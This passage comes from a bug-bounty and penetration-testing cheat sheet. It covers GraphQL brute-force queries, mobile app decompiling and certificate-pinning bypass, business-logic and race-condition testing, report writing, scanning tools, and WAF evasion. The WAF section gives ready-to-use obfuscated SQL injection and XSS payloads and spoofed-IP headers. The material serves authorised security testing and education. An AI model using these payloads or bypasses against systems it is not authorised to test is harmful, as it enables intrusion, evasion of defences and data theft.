 │  Rate Limiting                            │
 │    X-Forwarded-For: 1.2.3.4 rotation      │
 └───────────────────────────────────────────┘
```

**GraphQL Specific:**

```graphql
# Introspection (discover schema)
{ __schema { types { name fields { name } } } }

# Batch query attack (bypass rate limiting)
[{"query":"mutation{login(u:\"a\",p:\"1\")}"},
 {"query":"mutation{login(u:\"a\",p:\"2\")}"},...]

# Field suggestion (if introspection disabled)
{ user { passward } }  ← typo triggers "Did you mean: password?"

# Alias attack
{ a: login(pass:"1") b: login(pass:"2") c: login(pass:"3") }
```

### Mobile Testing

```
 Android Attack Surface:      iOS Attack Surface:
 ┌──────────────────────┐     ┌──────────────────────┐
 │ APK (reversible)     │     │ IPA (extractable)    │
 │ AndroidManifest.xml  │     │ Info.plist           │
 │ Exported Activities  │     │ ATS exceptions       │
 │ Deeplinks            │     │ URL schemes          │
 │ Content Providers    │     │ Keychain storage     │
 │ Broadcast Receivers  │     │ NSUserDefaults       │
 │ Shared Preferences   │     │ Pasteboard leaks     │
 │ SQLite DBs           │     │ Binary protections   │
 └──────────────────────┘     └──────────────────────┘
```

**Android Testing Workflow:**

```bash
# 1. Decompile APK
apktool d target.apk -o ./decompiled
jadx-gui target.apk          # decompile to Java source

# 2. Grep for secrets in source
grep -r "api_key\|secret\|password\|token" ./decompiled
grep -r "http://" ./decompiled   # hardcoded URLs

# 3. Check manifest for exported components
grep -i "exported=\"true\"\|android:exported" decompiled/AndroidManifest.xml

# 4. Install and intercept traffic
adb install target.apk
# Set Burp proxy on device, install Burp CA cert
# For SSL pinning bypass:
frida -U -f com.target.app -l ssl-pinning-bypass.js

# 5. Dynamic analysis
adb logcat | grep -i "error\|secret\|token\|password"
adb shell run-as com.target.app ls /data/data/com.target.app/
```

**iOS Testing Workflow:**

```bash
# 1. Extract IPA (from jailbroken device or decrypted)
frida-ios-dump com.target.app    # dump from device

# 2. Static analysis
unzip target.ipa
strings Payload/Target.app/Target | grep -i "key\|secret\|api\|token"
plutil -p Payload/Target.app/Info.plist | grep -i "http\|key"

# 3. Runtime analysis (Frida)
frida -U -f com.target.app --no-pause -l bypass-jailbreak.js
# Hook methods, inspect arguments

# 4. Traffic interception
# Trust Burp cert in iOS Settings → General → About → Cert Trust
# SSL kill switch 2 for pinning bypass
```

**Certificate Pinning Bypass (both platforms):**

```javascript
// Frida script (ssl-pinning-bypass.js) — universal pattern
Java.perform(function() {
  var TrustManager = Java.use('javax.net.ssl.X509TrustManager');
  // Override checkClientTrusted / checkServerTrusted to do nothing
});

// Also try: objection, apk-mitm (repacks APK with disabled pinning)
```

```bash
# apk-mitm — easiest approach for Android
apk-mitm target.apk           # outputs target-patched.apk
adb install target-patched.apk
```

**Common Mobile Tools:**

| Tool | Purpose |
|------|---------|
| **apktool** | Decompile/recompile APK |
| **jadx / jadx-gui** | APK → readable Java source |
| **Frida** | Dynamic instrumentation (hook functions, bypass SSL) |
| **objection** | Frida-based runtime exploration CLI |
| **apk-mitm** | Patch APK to disable certificate pinning |
| **MobSF** | Automated static + dynamic analysis framework |
| **adb** | Android debug bridge — file system, logcat, shell |
| **Burp Suite** | Intercept mobile app traffic via proxy |

---

## 7. Business Logic Flaws

```
 Logic Flaw Examples:

 ┌─────────────────────────────────────────┐
 │ 1. NEGATIVE QUANTITY                    │
 │    Cart: item qty = -1 → get refund     │
 │                                         │
 │ 2. PRICE MANIPULATION                   │
 │    Intercept checkout, modify price=0.1 │
 │                                         │
 │ 3. COUPON REUSE                         │
 │    Apply same coupon multiple times     │
 │                                         │
 │ 4. WORKFLOW BYPASS                      │
 │    Skip step 2 of checkout → free items │
 │                                         │
 │ 5. RACE CONDITIONS                      │
 │    Redeem gift card twice simultaneously│
 │    Withdraw balance twice in parallel   │
 │                                         │
 │ 6. PRIVILEGE ESCALATION                 │
 │    Invite-only: forge invitation email  │
 │    Admin endpoint: no authz check       │
 └─────────────────────────────────────────┘
```

**Race Condition Testing:**

```python
# Turbo Intruder script (Burp extension)
# Send 20 requests simultaneously
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=20,
                           requestsPerConnection=1,
                           pipeline=False)
    for i in range(20):
        engine.queue(target.req)

def handleResponse(req, interesting):
    if '200' in req.response:
        table.add(req)
```

---

## 8. Reporting

### Severity Ratings (CVSS-aligned)

```
┌──────────────────────────────────────────────────────┐
│  CRITICAL (9.0-10.0)                                 │
│  └── Unauthenticated RCE, SQLi on admin DB,          │
│      account takeover of all users                   │
│                                                      │
│  HIGH (7.0-8.9)                                      │
│  └── Authenticated RCE, stored XSS (wide impact),   │
│      SSRF to internal services, privilege escalation │
│                                                      │
│  MEDIUM (4.0-6.9)                                    │
│  └── Reflected XSS, IDOR (limited data), CSRF        │
│      on sensitive actions, open redirect             │
│                                                      │
│  LOW (0.1-3.9)                                       │
│  └── Information disclosure, missing headers,        │
│      self-XSS, no-impact IDOR                        │
└──────────────────────────────────────────────────────┘
```

### Report Template

```
## Vulnerability: [Name]

**Severity:** Critical / High / Medium / Low
**CWE:** CWE-XXX
**CVSS Score:** X.X (Vector: ...)

### Summary
One paragraph: what is vulnerable, what an attacker can do, impact.

### Steps to Reproduce
1. Log in to https://target.com
2. Navigate to /profile
3. Intercept request with Burp Suite
4. Modify parameter `id` from `1337` to `1338`
5. Observe response contains victim's data

### Proof of Concept
[Screenshot / Video / Code]

### Impact
What data/functionality is at risk. Who is affected.
Worst-case scenario if fully exploited.

### Remediation
Specific, actionable fix recommendation.
```

### Report Writing Tips

```
DO:
  ✓ Clear reproduction steps (step-by-step)
  ✓ Annotated screenshots
  ✓ Proof of concept that shows impact
  ✓ Explain the root cause
  ✓ Suggest remediation
  ✓ State scope compliance explicitly

DON'T:
  ✗ Exaggerate severity
  ✗ Submit duplicates without checking
  ✗ Access data beyond what proves the bug
  ✗ Automate scans on production (unless permitted)
  ✗ Test out-of-scope assets
```

---

## 9. Tools Reference

### Essential Toolkit

```
RECON:
  subfinder      – passive subdomain enumeration
  amass          – active/passive subdomain enum
  httpx          – HTTP probing and fingerprinting
  nmap           – port scanning and service detection
  eyewitness     – website screenshots at scale
  katana         – web crawler / endpoint discovery
  gau            – fetch known URLs from AlienVault, Wayback

FUZZING:
  ffuf           – fast web fuzzer (dirs, params, subdomains)
  feroxbuster    – recursive content discovery
  wfuzz          – flexible web fuzzer

VULNERABILITY SCANNING:
  nuclei         – template-based vulnerability scanner
  nikto          – web server misconfiguration scanner
  dalfox         – XSS scanner

EXPLOITATION:
  sqlmap         – automated SQL injection
  XSStrike       – XSS detection and exploitation
  jwt_tool       – JWT analysis and attacks
  SSRFmap        – SSRF exploitation
  commix         – command injection automation

PROXY / INTERCEPT:
  Burp Suite Pro – industry standard (essential)
  OWASP ZAP      – open source alternative

WORDLISTS:
  SecLists       – comprehensive (github.com/danielmiessler/SecLists)
  OneListForAll  – merged mega wordlist
```

### Nuclei Quick Reference

```bash
# Scan with all templates
nuclei -l live_hosts.txt -o results.txt

# Specific severity
nuclei -l live_hosts.txt -severity critical,high

# Technology-specific
nuclei -l hosts.txt -tags wordpress,apache

# CVE scan
nuclei -l hosts.txt -tags cve -severity critical

# Custom template
nuclei -u https://target.com -t ./my-template.yaml
```

### Nuclei Template Example

```yaml
id: custom-api-key-exposure
info:
  name: API Key in Response
  severity: high
  tags: exposure,api

http:
  - method: GET
    path:
      - "{{BaseURL}}/api/config"
    matchers:
      - type: regex
        regex:
          - "api_key[\"']?\\s*[:=]\\s*[\"']?[A-Za-z0-9]{32,}"
```

---

## 10. WAF Bypass Techniques

```
 Request ──▶ WAF ──▶ Server
              │
              └── Signature match? Block.
                  No match?      Pass.

 Goal: craft payload that reaches the server
       but doesn't match WAF signatures.
```

### Encoding & Obfuscation

```
URL encoding:       ' → %27     / → %2F     < → %3C
Double URL encode:  ' → %2527   / → %252F
HTML entities:      < → &lt;    > → &gt;    " → &quot;
Unicode:            ' → '  / → /
Hex encoding:       A → \x41    / → \x2F
Case variation:     UNION → uNiOn → UnIoN
Whitespace alts:    space → %09 (tab) %0a (newline) %0d /**/ /*!*/
```

### SQL Injection WAF Bypass

```sql
-- Whitespace replacement
UNION/**/SELECT/**/1,2,3
UNION%09SELECT%091,2,3

-- Comment injection
UN/**/ION SEL/**/ECT 1,2,3
/*!UNION*/ /*!SELECT*/ 1,2,3

-- Case + encoding mix
%55nion %53elect 1,2,3     (U=55, S=53 in hex)

-- Scientific notation (MySQL)
id=1e0UNION SELECT...

-- sqlmap tamper scripts
--tamper=space2comment,between,randomcase,charencode,charunicodeencode
```

### XSS WAF Bypass

```javascript
// Tag/event variation
<svg/onload=alert(1)>
<body onpageshow=alert(1)>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>

// Encoding
<img src=x onerror=alert(1)>
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>

// String construction
<script>eval(atob('YWxlcnQoMSk='))</script>   // base64
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>

// Backtick (no parens)
<img src=x onerror=alert`1`>
```

### Header-Based Bypass

```http
X-Originating-IP: 127.0.0.1
X-Forwarded-For: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Host: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1
```

### Chunked Transfer / HTTP/2 Techniques

```bash
# Chunked transfer encoding can desync WAF vs server parsing
# Send payload split across chunks
# Use Burp HTTP Request Smuggler extension for CL.TE / TE.CL attacks

# HTTP/2 cleartext (h2c) upgrade bypass
# WAF inspects HTTP/1.1; upgrade header tunnels to h2c past it
curl --http2 https://target.com/ -H "Upgrade: h2c"
```

### Timing & Rate Bypass

```bash
# Slow down requests to avoid rate-based WAF rules
# Rotate IPs via X-Forwarded-For or actual proxies
# Use Burp Intruder with delays between requests
# Fragment payload across multiple requests (if state is kept)
```

---

## 11. Resources & Practice

### Practice Labs (Legal, Intentionally Vulnerable)

| Resource | URL | Focus |
|----------|-----|-------|
| **PortSwigger Web Academy** | portswigger.net/web-security | Full web vuln coverage, free |
| **HackTheBox** | hackthebox.com | Machines + web challenges |
| **TryHackMe** | tryhackme.com | Guided rooms, beginner-friendly |
| **PentesterLab** | pentesterlab.com | Web-specific, badge system |
| **DVWA** | github.com/digininja/DVWA | Self-hosted, all difficulties |
| **VulnHub** | vulnhub.com | Offline VM targets |
| **OWASP WebGoat** | github.com/WebGoat/WebGoat | Self-hosted OWASP labs |
| **Damn Vulnerable GraphQL** | github.com/dolevf/Damn-Vulnerable-GraphQL-Application | GraphQL-specific |

### Bug Bounty Writeup Resources

```
HackerOne Hacktivity:     hackerone.com/hacktivity      (disclosed reports)
Bugcrowd Crowdstream:     bugcrowd.com/crowdstream
PentesterLand:            pentester.land/list-of-bug-bounty-writeups.html
Medium (tag: bugbounty):  medium.com/tag/bug-bounty
InfoSec Writeups:         infosecwriteups.com
```

### Communities

```
Discord:  Bug Bounty Hunters (largest server)
          NahamSec Discord
Twitter:  #bugbountytips  @NahamSec  @brutelogic  @PortSwigger
Reddit:   r/netsec  r/bugbounty
YouTube:  NahamSec (live recon), STÖK, InsiderPhD (beginner)
```

### Learning Path (Beginner → Intermediate → Advanced)

```
Beginner:
  1. PortSwigger Web Academy (complete free labs)
  2. TryHackMe — Jr Penetration Tester path
  3. First bounties: Bugcrowd/HackerOne public programs
     Start with low-hanging: info disclosure, open redirects

Intermediate:
  4. PentesterLab Pro — badge tracks
  5. Read disclosed HackerOne reports for your target's stack
  6. Build recon automation (bash pipelines, nuclei templates)
  7. Focus on business logic — less automated competition

Advanced:
  8. Source-assisted testing (open source targets)
  9. Custom Burp extensions / Nuclei templates
  10. Research novel attack classes, write CVEs
  11. Private programs (Synack, HackerOne private invites)
```

### Methodology Frameworks

```
OWASP Testing Guide (OTG):  owasp.org/www-project-web-security-testing-guide
OWASP WSTG checklist:       github.com/OWASP/wstg
Bug Bounty Methodology:     github.com/jhaddix/tbhm (The Bug Hunter's Methodology)
```

---

## Legal & Ethics Reminder

```
┌──────────────────────────────────────────────────────┐
│  BEFORE YOU START — ALWAYS VERIFY:                   │
│                                                      │
│  ☐ Target is listed in program scope                 │
│  ☐ Subdomain/IP is in scope (check carefully)        │
│  ☐ You understand what is OUT of scope               │
│  ☐ No automated scanning unless explicitly allowed   │
│  ☐ Do not access/exfiltrate real user data           │
│  ☐ Stop and report — don't continue exploiting       │
│  ☐ Save all evidence (timestamps, request/response)  │
│                                                      │
│  Bug bounty programs are legal contracts.            │
│  Violating scope = unauthorized access = illegal.    │
└──────────────────────────────────────────────────────┘
```
